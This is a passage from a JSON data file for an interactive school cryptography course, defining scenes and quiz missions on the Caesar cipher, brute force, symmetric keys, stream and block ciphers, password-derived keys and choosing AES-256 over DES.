        "ans": 1
       },
       {
        "id": "b",
        "l": "The secret form 7F3A9C…",
        "opts": [
         "plaintext",
         "algorithm",
         "ciphertext"
        ],
        "ans": 2
       },
       {
        "id": "c",
        "l": "Hiding the data",
        "opts": [
         "decryption",
         "encryption",
         "hashing"
        ],
        "ans": 1
       },
       {
        "id": "d",
        "l": "Restoring the data",
        "opts": [
         "decryption",
         "encryption",
         "brute force"
        ],
        "ans": 0
       }
      ],
      "ok": "✅ <b>Plaintext</b> → <b>encryption</b> → <b>ciphertext</b> → <b>decryption</b> → plaintext.",
      "focus": "bmon"
     },
     {
      "k": "choose",
      "t": "Explain why the spy cannot read KHOOR",
      "sec": "intro",
      "on": "spy",
      "say": "**Step 6.** Click the **Spy note**.",
      "q": "HELLO was changed into KHOOR. Why can't the spy understand it?",
      "opts": [
       "KHOOR is a real word",
       "The spy does not know the secret rule (key)",
       "The note is too short",
       "The spy cannot read English"
      ],
      "ans": 1,
      "bad": {
       "0": "KHOOR is not a real word — that is the point.",
       "3": "Language is not the problem; the secret rule is."
      },
      "ok": "✅ Without the <b>key</b> (the secret rule) the spy cannot turn KHOOR back into HELLO.",
      "fx": [
       {
        "o": "spy",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort the actions into the 4 goals of cryptography",
      "sec": "goals",
      "say": "**Step 7.** Put every action under the **goal** it gives.",
      "focus": "goals",
      "buckets": [
       {
        "l": "Confidentiality",
        "c": "#2563eb"
       },
       {
        "l": "Integrity",
        "c": "#16a34a"
       },
       {
        "l": "Authentication",
        "c": "#7c3aed"
       },
       {
        "l": "Non-repudiation",
        "c": "#d97706"
       }
      ],
      "items": [
       {
        "txt": "The banking app hides your balance.",
        "b": 0,
        "why": "Only the right people can read it."
       },
       {
        "txt": "A hash shows the contract was not altered.",
        "b": 1,
        "why": "Integrity = data is not changed."
       },
       {
        "txt": "The app checks your login.",
        "b": 2,
        "why": "Proof of who you are."
       },
       {
        "txt": "The sender cannot deny sending the contract later.",
        "b": 3,
        "why": "That is non-repudiation."
       },
       {
        "txt": "The app warns you if an amount is changed.",
        "b": 1,
        "why": "A changed amount breaks integrity."
       },
       {
        "txt": "Encryption hides the contract's content.",
        "b": 0,
        "why": "Hiding content = confidentiality."
       }
      ],
      "ok": "✅ Confidentiality · Integrity · Authentication · Non-repudiation — the four <b>goals of cryptography</b>.",
      "fx": [
       {
        "o": "goals",
        "do": "screen",
        "v": [
         "#g ✔ CONFIDENTIALITY",
         "#g ✔ INTEGRITY",
         "#g ✔ AUTHENTICATION",
         "#g ✔ NON-REPUDIATION"
        ]
       }
      ]
     },
     {
      "k": "choose",
      "t": "Match the digital signature to its goal",
      "sec": "goals",
      "on": "contract",
      "say": "**Step 8.** Click the **Signed contract**.",
      "q": "The contract has a **digital signature**. Which goal stops the sender from saying “I never sent it”?",
      "opts": [
       "Confidentiality",
       "Integrity",
       "Non-repudiation",
       "Speed"
      ],
      "ans": 2,
      "bad": {
       "0": "Confidentiality hides the content.",
       "1": "Integrity shows it was not changed."
      },
      "ok": "✅ <b>Non-repudiation</b>: the signature proves who sent it, so the sender cannot deny it.",
      "fx": [
       {
        "o": "contract",
        "do": "badge",
        "v": "✍️ cannot deny",
        "c": "#d97706"
       }
      ]
     }
    ]
   },
   "w15Audit": {
    "title": "Eve, the Wheel & the Key Audit",
    "q": "Why is the Caesar cipher weak, and what makes a key strong?",
    "guide": "cryptoW15",
    "icon": "🕵️",
    "tag": "SCHOOL · NOTE, OFFICES & AUDIT",
    "h3": "From a classroom note to the company server room",
    "story": "**Mia** and **Leo** pass secret notes with a Caesar wheel. **Eve** intercepts one. Then you visit two company offices that share an **AES key** and help an **audit** of old encrypted files.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f3a5f",
     "pat": "grid",
     "night": true,
     "accent": "#a78bfa"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "CLASSROOM NOTE · OFFICES · KEY AUDIT",
      "nolabel": true
     },
     {
      "t": "person",
      "id": "mia",
      "x": -7.2,
      "z": -1.4,
      "c": "#be185d",
      "style": "hijab",
      "hc": "#f472b6",
      "label": "Mia",
      "r": 25
     },
     {
      "t": "person",
      "id": "leo",
      "x": -3.4,
      "z": -1.4,
      "c": "#1d4ed8",
      "style": "suit",
      "label": "Leo",
      "r": -25
     },
     {
      "t": "letter",
      "id": "note",
      "x": -5.3,
      "z": 0.6,
      "w": 1.2,
      "h": 1.5,
      "label": "Note: FDW",
      "txt": "NOTE\nFDW\n(key 3)"
     },
     {
      "t": "person",
      "id": "eve",
      "x": -5.4,
      "z": 3.4,
      "c": "#111827",
      "style": "hood",
      "label": "Eve",
      "r": 0
     },
     {
      "t": "board",
      "id": "bf",
      "x": -1.6,
      "z": 3.8,
      "w": 2.8,
      "h": 1.6,
      "label": "Eve's screen",
      "txt": [
       "#y KHOOR",
       "#m 1 JGNNQ",
       "#m 2 IFMMP",
       "#m 3 ?????"
      ],
      "stitle": "BRUTE FORCE"
     },
     {
      "t": "building",
      "id": "offA",
      "x": 1.2,
      "z": -3.6,
      "w": 2.4,
      "h": 3.0,
      "label": "Office A",
      "c": "#cbd5e1"
     },
     {
      "t": "building",
      "id": "offB",
      "x": 6.6,
      "z": -3.6,
      "w": 2.4,
      "h": 3.0,
      "label": "Office B",
      "c": "#cbd5e1"
     },
     {
      "t": "card",
      "id": "key",
      "x": 1.6,
      "z": -0.6,
      "c": "#facc15",
      "label": "Shared AES key",
      "s": 1.4
     },
     {
      "t": "tunnel",
      "id": "tun",
      "x": 3.9,
      "z": -3.6,
      "label": "Nightly backups"
     },
     {
      "t": "safe",
      "id": "des",
      "x": 1.2,
      "z": 2.8,
      "label": "Old files · DES 56-bit"
     },
     {
      "t": "server",
      "id": "aes",
      "x": 5.0,
      "z": 2.4,
      "c": "#065f46",
      "label": "New · AES-256",
      "s": 1.1
     },
     {
      "t": "board",
      "id": "kl",
      "x": 7.6,
      "z": 1.0,
      "w": 2.6,
      "h": 1.6,
      "label": "Key sizes",
      "txt": [
       "#r Caesar  25 keys",
       "#y DES     56-bit",
       "#b AES-128 128-bit",
       "#g AES-256 256-bit"
      ],
      "stitle": "KEY LENGTH"
     }
    ],
    "links": [
     {
      "id": "lt",
      "a": "offA",
      "b": "offB",
      "t": "tunnel",
      "c": "#94a3b8",
      "ya": 1.6,
      "yb": 1.6,
      "arc": 1.2,
      "pk": 4
     }
    ],
    "missions": [
     {
      "k": "pick",
      "t": "Find the two friends who share key 3",
      "sec": "caesar",
      "say": "**Step 1.** Two friends agreed on the shift **3** before class. Click **both** of them.",
      "on": [
       "mia",
       "leo"
      ],
      "need": 2,
      "no": {
       "eve": "Eve does NOT know the key — she only intercepts the note."
      },
      "ok": "✅ <b>Mia</b> and <b>Leo</b> share the key 3. The key is the secret.",
      "fx": [
       {
        "o": "mia",
        "do": "badge",
        "v": "🔑 key 3",
        "c": "#d97706"
       },
       {
        "o": "leo",
        "do": "badge",
        "v": "🔑 key 3",
        "c": "#d97706"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Decrypt Mia's note with the wheel",
      "sec": "wheel",
      "on": "note",
      "say": "**Step 2.** Mia encrypted a word and passed the note. Click the **Note: FDW**.",
      "q": "Leo turns his wheel **back by 3**. What did Mia write?",
      "opts": [
       "DOG",
       "CAT",
       "BAT",
       "IGZ"
      ],
      "ans": 1,
      "bad": {
       "3": "That is shifting FORWARD by 3. To decrypt, shift BACK.",
       "2": "F back 3 is C, not B."
      },
      "ok": "✅ F→C, D→A, W→T: <b>CAT</b>. Decryption shifts every letter back by the key.",
      "fx": [
       {
        "o": "note",
        "do": "badge",
        "v": "CAT ✔",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Name Eve's attack",
      "sec": "brute",
      "on": "eve",
      "say": "**Step 3.** Eve has the note **KHOOR** but no key. Click **Eve**.",
      "q": "How can Eve read it without the key?",
      "opts": [
       "She asks Leo for the key",
       "She tries every possible key — a brute-force attack",
       "She cannot read it, ever",
       "She uses a stronger computer to guess the PIN"
      ],
      "ans": 1,
      "bad": {
       "2": "The Caesar cipher is weak — it can be broken quickly.",
       "0": "Attackers do not ask for keys."
      },
      "ok": "✅ A <b>brute-force attack</b> tries every key until the message makes sense.",
      "fx": [
       {
        "o": "eve",
        "do": "badge",
        "v": "🔓 brute force",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "order",
      "t": "Put Eve's brute-force steps in order",
      "sec": "brute",
      "say": "**Step 4.** Put Eve's attack on **KHOOR** in the right order.",
      "focus": "bf",
      "items": [
       "Intercept the note KHOOR",
       "Try shift 1 → JGNNQ",
       "Try shift 2 → IFMMP",
       "Try shift 3 → HELLO, a real word",
       "Read the secret message"
      ],
      "ok": "✅ At shift 3 the text becomes <b>HELLO</b> — a real word, so the key is found.",
      "fx": [
       {
        "o": "bf",
        "do": "screen",
        "v": [
         "#y KHOOR",
         "#m 1 JGNNQ",
         "#m 2 IFMMP",
         "#g 3 HELLO ✔"
        ]
       }
      ]
     },
     {
      "k": "form",
      "t": "Measure the Caesar key space",
      "sec": "brute",
      "say": "**Step 5.** Look at **Eve's screen** and think about the alphabet.",
      "focus": "bf",
      "fields": [
       {
        "id": "n",
        "l": "Keys Eve must try (at most)",
        "opts": [
         "25",
         "1,000",
         "2⁵⁶",
         "1 million"
        ],
        "ans": 0
       },
       {
        "id": "t",
        "l": "Time needed",
        "opts": [
         "a few seconds",
         "100 years",
         "never"
        ],
        "ans": 0
       }
      ],
      "ok": "✅ Only <b>25 keys</b> — a tiny <b>key space</b>, broken in seconds. This is why modern systems use stronger ciphers.",
      "fx": [
       {
        "o": "eve",
        "do": "shake",
        "v": 600
       }
      ]
     },
     {
      "k": "drag",
      "t": "Share the AES key with Office B",
      "sec": "sym",
      "from": "key",
      "to": "offB",
      "say": "**Step 6.** Office A and Office B exchange backups every night. First they must **share one AES key in a secure way**. Drag the **Shared AES key** onto **Office B**.",
      "ok": "✅ Both offices now hold the <b>same secret key</b>.",
      "fx": [
       {
        "o": "offB",
        "do": "badge",
        "v": "🔑 same key",
        "c": "#16a34a"
       },
       {
        "o": "offA",
        "do": "badge",
        "v": "🔑 same key",
        "c": "#16a34a"
       },
       {
        "o": "lt",
        "do": "color",
        "v": "#22c55e"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Name the encryption the offices use",
      "sec": "sym",
      "on": "offB",
      "say": "**Step 7.** The backups travel through the tunnel. Click **Office B**.",
      "q": "One key encrypts AND decrypts the backups. What is this called, and what is its big problem?",
      "opts": [
       "Symmetric encryption — the key must be shared safely (key distribution problem)",
       "Symmetric encryption — it is too slow for large files",
       "Hashing — it cannot be reversed",
       "Brute force — it tries all keys"
      ],
      "ans": 0,
      "bad": {
       "1": "Symmetric encryption is FAST and good for large files.",
       "2": "A hash is one-way; backups must be decrypted again."
      },
      "ok": "✅ <b>Symmetric encryption</b> (e.g. AES): fast, but the key must be shared safely — the <b>key distribution problem</b>.",
      "fx": [
       {
        "o": "offB",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "choose",
      "t": "Fix the weak DES files in the audit",
      "sec": "keylen",
      "on": "des",
      "say": "**Step 8.** The audit finds old files. Click **Old files · DES 56-bit**.",
      "q": "What should the security team do?",
      "opts": [
       "Nothing — 56 bits is long enough",
       "Re-encrypt with AES-256 and change keys regularly",
       "Switch to the Caesar cipher",
       "Delete the key and keep the files"
      ],
      "ans": 1,
      "bad": {
       "0": "DES is old and weak.",
       "2": "Caesar has only 25 keys!",
       "3": "Then nobody can ever read the files."
      },
      "ok": "✅ <b>AES-256</b> has a far longer key, so brute force becomes impractical. Keys are also changed regularly.",
      "fx": [
       {
        "o": "des",
        "do": "label",
        "v": "Re-encrypted · AES-256"
       },
       {
        "o": "aes",
        "do": "badge",
        "v": "✔ AES-256",
        "c": "#16a34a"
       },
       {
        "o": "kl",
        "do": "pulse",
        "v": 1500
       }
      ]
     }
    ]
   },
   "w16Ravi": {
    "title": "Ravi, Mona & the Shared Key",
    "q": "How does one shared key protect a message, a call and a file?",
    "guide": "cryptoW16",
    "icon": "🔐",
    "tag": "MESSAGING APP · SHARED KEY",
    "h3": "Ravi → Mona: one secret key",
    "story": "**Ravi** wants to send **Mona** a private message, make a **live video call** and share a **file**. A **hacker** is watching the network. Use **symmetric key cryptography**.",
    "env": {
     "floor": "#0f2a2a",
     "wall": "#134e4a",
     "pat": "grid",
     "night": true,
     "accent": "#14b8a6"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "MESSAGING APP · SYMMETRIC KEY",
      "nolabel": true
     },
     {
      "t": "person",
      "id": "ravi",
      "x": -6.6,
      "z": -1.6,
      "c": "#1d4ed8",
      "style": "suit",
      "label": "Ravi",
      "r": 20
     },
     {
      "t": "laptop",
      "id": "rlap",
      "x": -6.4,
      "z": 0.8,
      "label": "Ravi's laptop",
      "txt": [
       "#w Meet at the",
       "#w library at 4"
      ],
      "stitle": "CHAT"
     },
     {
      "t": "card",
      "id": "key",
      "x": -3.8,
      "z": -2.8,
      "c": "#facc15",
      "label": "Secret key",
      "s": 1.4
     },
     {
      "t": "router",
      "id": "net",
      "x": 0,
      "z": -3.4,
      "label": "Network"
     },
     {
      "t": "person",
      "id": "hack",
      "x": 0,
      "z": 0.6,
      "c": "#111827",
      "style": "hood",
      "label": "Hacker",
      "r": 0
     },
     {
      "t": "person",
      "id": "mona",
      "x": 6.6,
      "z": -1.6,
      "c": "#7c3aed",
      "style": "hijab",
      "hc": "#a78bfa",
      "label": "Mona",
      "r": -20
     },
     {
      "t": "laptop",
      "id": "mlap",
      "x": 6.4,
      "z": 0.8,
      "label": "Mona's laptop",
      "txt": [
       "#m waiting…"
      ],
      "stitle": "CHAT"
     },
     {
      "t": "monitor",
      "id": "call",
      "x": -5.6,
      "z": 3.8,
      "w": 2.2,
      "label": "Live video call",
      "txt": [
       "#g ● LIVE",
       "#w data arrives",
       "#w all the time"
      ],
      "stitle": "VIDEO CALL"
     },
     {
      "t": "folder",
      "id": "file",
      "x": 5.6,
      "z": 3.8,
      "label": "Shared file (2 MB)",
      "s": 1.5
     },
     {
      "t": "pad",
      "id": "ps",
      "x": -2.0,
      "z": 3.6,
      "r0": 1.0,
      "c": "#0e7490",
      "label": "Stream lane"
     },
     {
      "t": "pad",
      "id": "pb",
      "x": 2.0,
      "z": 3.6,
      "r0": 1.0,
      "c": "#4c1d95",
      "label": "Block lane"
     }
    ],
    "links": [
     {
      "id": "l1",
      "a": "rlap",
      "b": "net",
      "c": "#94a3b8"
     },
     {
      "id": "l2",
      "a": "net",
      "b": "mlap",
      "c": "#94a3b8"
     },
     {
      "id": "l3",
      "a": "net",
      "b": "hack",
      "c": "#ef4444",
      "pc": "#fca5a5",
      "pk": 2
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Prepare before sending: share a key",
      "sec": "symk",
      "on": "ravi",
      "say": "**Step 1.** Click **Ravi**. He wants to send a private message to Mona.",
      "q": "What must Ravi and Mona do **before** he sends it?",
      "opts": [
       "Share the same secret key in advance",
       "Send the key inside the message",
       "Nothing — the network is safe",
       "Choose two different keys"
      ],
      "ans": 0,
      "bad": {
       "1": "Then the hacker gets the key too.",
       "3": "Symmetric cryptography uses ONE key for both sides."
      },
      "ok": "✅ Both sides must <b>know the same key</b> — shared in advance.",
      "fx": [
       {
        "o": "ravi",
        "do": "badge",
        "v": "🔑 ready",
        "c": "#d97706"
       }
      ]
     },
     {
      "k": "drag",
      "t": "Give Mona a copy of the secret key",
      "sec": "symk",
      "from": "key",
      "to": "mona",
      "say": "**Step 2.** Drag the **Secret key** onto **Mona** (they meet in person to share it).",
      "ok": "✅ Ravi and Mona now hold the <b>same secret key</b>.",
      "fx": [
       {
        "o": "mona",
        "do": "badge",
        "v": "🔑 same key",
        "c": "#16a34a"
       },
       {
        "o": "l1",
        "do": "color",
        "v": "#22c55e"
       },
       {
        "o": "l2",
        "do": "color",
        "v": "#22c55e"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what the hacker sees",
      "sec": "symk",
      "on": "hack",
      "say": "**Step 3.** Ravi encrypts the message and sends it. Click the **Hacker**.",
      "q": "What does the hacker on the network see?",
      "opts": [
       "“Meet at the library at 4”",
       "Only ciphertext",
       "The secret key",
       "Mona's password"
      ],
      "ans": 1,
      "bad": {
       "0": "The message was encrypted before it left.",
       "2": "The key was shared in person, not over the network."
      },
      "ok": "✅ The hacker sees only <b>ciphertext</b>.",
      "fx": [
       {
        "o": "hack",
        "do": "badge",
        "v": "🤷 ciphertext",
        "c": "#d97706"
       },
       {
        "o": "rlap",
        "do": "screen",
        "v": [
         "#g SENT 🔒",
         "#y 9C 2E 71 A0…"
        ]
       }
      ]
     },
     {
      "k": "choose",
      "t": "Decrypt the message at Mona's laptop",
      "sec": "symk",
      "on": "mlap",
      "say": "**Step 4.** The ciphertext arrives. Click **Mona's laptop**.",
      "q": "Which key does Mona use to decrypt it?",
      "opts": [
       "A new random key",
       "The hacker's key",
       "The same secret key Ravi used",
       "No key is needed"
      ],
      "ans": 2,
      "bad": {
       "0": "A different key gives unreadable text."
      },
      "ok": "✅ <b>One secret key</b> for encryption AND decryption.",
      "fx": [
       {
        "o": "mlap",
        "do": "screen",
        "v": [
         "#g Meet at the",
         "#g library at 4 ✔"
        ]
       }
      ]
     },
     {
      "k": "choose",
      "t": "Explain the house key example",
      "sec": "symk",
      "on": "key",
      "say": "**Step 5.** Click the **Secret key**.",
      "q": "A house key locks and unlocks the same door. What does that tell you about a symmetric key?",
      "opts": [
       "Only the owner can lock",
       "Anyone with a copy can both encrypt and decrypt",
       "It can only decrypt",
       "It changes every second"
      ],
      "ans": 1,
      "bad": {
       "0": "Anyone with a copy can lock AND unlock."
      },
      "ok": "✅ <b>Anyone with a copy</b> can do both — so the key must be kept secret.",
      "fx": [
       {
        "o": "key",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort the data into stream or block cipher",
      "sec": "blk",
      "say": "**Step 6.** Decide which cipher type protects each item.",
      "focus": "ps",
      "buckets": [
       {
        "l": "🌊 Stream cipher",
        "c": "#0e7490"
       },
       {
        "l": "🧱 Block cipher",
        "c": "#6d28d9"
       }
      ],
      "items": [
       {
        "txt": "The live video call — data arrives continuously.",
        "b": 0,
        "why": "Continuous data → stream cipher."
       },
       {
        "txt": "The shared 2 MB file.",
        "b": 1,
        "why": "A file is split into blocks."
       },
       {
        "txt": "Encrypts data bit by bit with a key stream.",
        "b": 0,
        "why": "That is how a stream cipher works."
       },
       {
        "txt": "Encrypts fixed-size 128-bit blocks.",
        "b": 1,
        "why": "Fixed-size blocks = block cipher."
       },
       {
        "txt": "ChaCha20",
        "b": 0,
        "why": "ChaCha20 is a stream cipher."
       },
       {
        "txt": "AES",
        "b": 1,
        "why": "AES is a block cipher."
       }
      ],
      "ok": "✅ <b>Stream</b> (ChaCha20) for live data · <b>Block</b> (AES) for files.",
      "fx": [
       {
        "o": "call",
        "do": "badge",
        "v": "🌊 stream",
        "c": "#0e7490"
       },
       {
        "o": "file",
        "do": "badge",
        "v": "🧱 block",
        "c": "#6d28d9"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Choose the mode of operation",
      "sec": "blk",
      "on": "file",
      "say": "**Step 7.** Click the **Shared file**. It is split into 128-bit blocks for AES.",
      "q": "Block ciphers use a **mode of operation**. Which one is named in your guide?",
      "opts": [
       "GCM",
       "SHA-256",
       "ChaCha20",
       "PBKDF2"
      ],
      "ans": 0,
      "bad": {
       "1": "SHA-256 is a hash function.",
       "2": "ChaCha20 is a stream cipher.",
       "3": "PBKDF2 turns a password into a key."
      },
      "ok": "✅ <b>GCM</b> is a mode of operation for block ciphers such as AES.",
      "fx": [
       {
        "o": "pb",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "choose",
      "t": "Explain the parcel-box example",
      "sec": "blk",
      "on": "pb",
      "say": "**Step 8.** Click the **Block lane**.",
      "q": "Which picture matches a **block cipher**?",
      "opts": [
       "Scrambling a live talk word by word",
       "Locking one parcel box at a time",
       "Shouting the message louder",
       "Writing the message twice"
      ],
      "ans": 1,
      "bad": {
       "0": "That is a stream cipher."
      },
      "ok": "✅ A block cipher locks <b>one box (block) at a time</b>; a stream cipher scrambles a live talk word by word.",
      "fx": [
       {
        "o": "pb",
        "do": "badge",
        "v": "📦 one block at a time",
        "c": "#6d28d9"
       }
      ]
     }
    ]
   },
   "w16Vault": {
    "title": "Fatima's Salary File",
    "q": "How does a password protect an encrypted file?",
    "guide": "cryptoW16",
    "icon": "🗂️",
    "tag": "FINANCE OFFICE · FILE VAULT",
    "h3": "Finance office — encrypting a salary file",
    "story": "**Fatima** must email a **salary file** to her **accountant**. She protects it with a password. An **attacker** steals a copy and starts guessing. Then the bank's security officer picks an **algorithm**.",
    "env": {
     "floor": "#1f2937",
     "wall": "#312e81",
     "pat": "grid",
     "night": true,
     "accent": "#f59e0b"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "FINANCE OFFICE · FILE ENCRYPTION",
      "nolabel": true
     },
     {
      "t": "person",
      "id": "fat",
      "x": -7.0,
      "z": -1.6,
      "c": "#be123c",
      "style": "hijab",
      "hc": "#fb7185",
      "label": "Fatima",
      "r": 20
     },
     {
      "t": "pc",
      "id": "fpc",
      "x": -5.0,
      "z": -3.4,
      "label": "Fatima's PC",
      "txt": [
       "#w salary.xlsx",
       "#y password: ?"
      ],
      "stitle": "ENCRYPT TOOL"
     },
     {
      "t": "safe",
      "id": "vault",
      "x": -2.0,
      "z": -0.6,
      "label": "salary.xlsx · AES-256"
     },
     {
      "t": "phone",
      "id": "ph",
      "x": -4.4,
      "z": 1.6,
      "label": "Phone call",
      "txt": [
       "#g CALLING",
       "#w Accountant"
      ],
      "stitle": "PHONE",
      "timer": false,
      "s": 1.2
     },
     {
      "t": "person",
      "id": "acc",
      "x": 2.6,
      "z": -1.6,
      "c": "#0f766e",
      "style": "ghutra",
      "label": "Accountant",
      "r": -15
     },
     {
      "t": "person",
      "id": "att",
      "x": -0.4,
      "z": 3.4,
      "c": "#111827",
      "style": "hood",
      "label": "Attacker",
      "r": 0
     },
     {
      "t": "board",
      "id": "salt",
      "x": -5.6,
      "z": 4.0,
      "w": 2.8,
      "h": 1.6,
      "label": "Ravi & Mona",
      "txt": [
       "#w both: Sunny123",
       "#y + different salt",
       "#b 100,000 rounds"
      ],
      "stitle": "KDF"
     },
     {
      "t": "cyl",
      "id": "a1",
      "x": 4.6,
      "z": 1.4,
      "h": 0.8,
      "r0": 0.6,
      "c": "#7f1d1d",
      "label": "DES · 56-bit"
     },
     {
      "t": "cyl",
      "id": "a2",
      "x": 6.4,
      "z": 1.4,
      "h": 1.0,
      "r0": 0.6,
      "c": "#9a3412",
      "label": "3DES"
     },
     {
      "t": "cyl",
      "id": "a3",
      "x": 4.6,
      "z": 3.6,
      "h": 1.6,
      "r0": 0.6,
      "c": "#166534",
      "label": "AES-256"
     },
     {
      "t": "cyl",
      "id": "a4",
      "x": 6.4,
      "z": 3.6,
      "h": 1.4,
      "r0": 0.6,
      "c": "#0e7490",
      "label": "ChaCha20"
     },
     {
      "t": "board",
      "id": "grp",
      "x": 7.6,
      "z": -1.8,
      "w": 2.6,
      "h": 1.5,
      "label": "Keys needed",
      "txt": [
       "#w 2 friends → 1",
       "#w 5 friends → ?",
       "#w 100 staff → ?"
      ],
      "stitle": "KEY MGMT"
     }
    ],
    "links": [
     {
      "id": "l1",
      "a": "fpc",
      "b": "acc",
      "c": "#94a3b8",
      "arc": 1.6
     },
     {
      "id": "l2",
      "a": "vault",
      "b": "att",
      "c": "#ef4444",
      "pc": "#fca5a5",
      "pk": 2
     }
    ],
    "missions": [
     {
      "k": "order",
      "t": "Put Fatima's six steps in order",
      "sec": "filepw",
      "say": "**Step 1.** Put Fatima's file-encryption steps in the right order.",
      "focus": "fpc",
      "items": [
       "Choose the salary file",
       "Set a strong password",
       "The tool derives a key from the password",
       "Encrypt the file with AES-256",
       "Email the encrypted file",
       "The accountant decrypts it with the password"
      ],
      "ok": "✅ Password → <b>key</b> → <b>AES-256</b> encryption → send → decrypt.",
      "fx": [
       {
        "o": "fpc",
        "do": "screen",
        "v": [
         "#g salary.xlsx",
         "#g 🔒 AES-256"
        ]
       },
       {
        "o": "vault",
        "do": "badge",
        "v": "🔒 locked",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what the password becomes",
      "sec": "filepw",
      "on": "vault",
      "say": "**Step 2.** Click the locked file **salary.xlsx · AES-256**.",
      "q": "Before the file is locked, the password is turned into…",
      "opts": [
       "a hash that is emailed with the file",
       "an encryption key",
       "a second file",
       "a digital certificate"
      ],
      "ans": 1,
      "bad": {
       "0": "Nothing secret is emailed with the file."
      },
      "ok": "✅ The password is turned into an <b>encryption key</b>, then the file is locked.",
      "fx": [
       {
        "o": "vault",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "choose",
      "t": "Share the password safely",
      "sec": "filepw",
      "on": "ph",
      "say": "**Step 3.** The accountant needs the password. Click the **Phone call**.",
      "q": "Why does Fatima share the password **by phone** and not in the same email?",
      "opts": [
       "Phones are faster",
       "If the email is stolen, the password is not with the file",
       "Emails cannot carry passwords",
       "The accountant has no email"
      ],
      "ans": 1,
      "bad": {
       "2": "They can — that is exactly the danger."
      },
      "ok": "✅ A <b>different channel</b>: whoever steals the email still does not have the password.",
      "fx": [
       {
        "o": "acc",
        "do": "badge",
        "v": "🔓 opened",
        "c": "#16a34a"
       },
       {
        "o": "l1",
        "do": "color",
        "v": "#22c55e"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Explain why salted keys are different",
      "sec": "kdf",
      "on": "salt",
      "say": "**Step 4.** Click the **Ravi & Mona** board.",
      "q": "Both chose **Sunny123**, but their final keys are completely different. Why?",
      "opts": [
       "The tool adds a different random salt for each user",
       "Ravi typed it faster",
       "Keys are chosen at random without the password",
       "Mona used capital letters"
      ],
      "ans": 0,
      "bad": {
       "2": "The key IS made from the password — plus the salt."
      },
      "ok": "✅ A different <b>salt</b> + 100,000 <b>rounds</b> (PBKDF2) → different keys. Cracking one does not reveal the other.",
      "fx": [
       {
        "o": "salt",
        "do": "screen",
        "v": [
         "#w both: Sunny123",
         "#g Ravi key: 7A1F…",
         "#g Mona key: C40B…"
        ]
       }
      ]
     },
     {
      "k": "choose",
      "t": "Pick the password that survives the attacker",
      "sec": "strong",
      "on": "att",
      "say": "**Step 5.** The attacker stole the encrypted file and tests **billions of guesses per second**. Click the **Attacker**.",
      "q": "Which password would survive the longest?",
      "opts": [
       "Sunny123",
       "password",
       "an 8-character password",
       "a 6-word random passphrase"
      ],
      "ans": 3,
      "bad": {
       "0": "Common patterns fall very fast.",
       "1": "A common password fails at once.",
       "2": "8 characters only last days."
      },
      "ok": "✅ A <b>long, random</b> passphrase makes the number of guesses huge — hundreds of thousands of years.",
      "fx": [
       {
        "o": "att",
        "do": "badge",
        "v": "⏳ still guessing…",
        "c": "#d97706"
       },
       {
        "o": "att",
        "do": "shake",
        "v": 600
       }
      ]
     },
     {
      "k": "pick",
      "t": "Reject the old algorithms",
      "sec": "algos",
      "say": "**Step 6.** The bank's security officer chooses an algorithm. Click the **two** algorithms that must **NOT** be chosen for new systems.",
      "on": [
       "a1",
       "a2"
      ],
      "need": 2,
      "no": {
       "a3": "AES-256 is today's standard.",
       "a4": "ChaCha20 is a modern stream cipher."
      },
      "ok": "✅ <b>DES</b> is broken (56-bit) and <b>3DES</b> is being retired.",
      "fx": [
       {
        "o": "a1",
        "do": "badge",
        "v": "✖ broken",
        "c": "#dc2626"
       },
       {
        "o": "a2",
        "do": "badge",
        "v": "✖ retiring",
        "c": "#d97706"
       }
      ]
     },
     {
      "k": "form",
      "t": "Choose algorithms for data and the mobile app",
      "sec": "algos",
      "say": "**Step 7.** Complete the security officer's decision.",
      "focus": "a3",
      "fields": [
       {
        "id": "d",
        "l": "Algorithm for the bank's data",
        "opts": [
         "DES",
         "AES-256",
         "Caesar"
        ],
        "ans": 1
       },
       {
        "id": "m",
        "l": "Algorithm for the mobile app",
        "opts": [
         "ChaCha20",
         "3DES",
         "DES"
        ],
        "ans": 0
       },
       {
        "id": "b",
        "l": "Adding ONE bit to a key…",
        "opts": [
         "adds one key",
         "doubles the number of keys",
         "changes nothing"
        ],
        "ans": 1
       }
      ],
      "ok": "✅ <b>AES-256</b> for data, <b>ChaCha20</b> for the app. Each extra bit <b>doubles</b> the keys.",
      "fx": [
       {
        "o": "a3",
        "do": "badge",
        "v": "✔ data",
        "c": "#16a34a"
       },
       {
        "o": "a4",
        "do": "badge",
        "v": "✔ mobile",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "form",
      "t": "Count keys for a growing group",
      "sec": "limits",
      "say": "**Step 8.** Every **pair** of users needs its own symmetric key. Look at the **Keys needed** board.",
      "focus": "grp",
      "fields": [
       {
        "id": "f",
        "l": "5 friends need",
        "opts": [
         "5 keys",
         "10 keys",
         "25 keys"
        ],
        "ans": 1
       },
       {
        "id": "h",
        "l": "100 employees need",
        "opts": [
         "100 keys",
         "200 keys",
         "4,950 keys"
        ],
        "ans": 2
       }
      ],
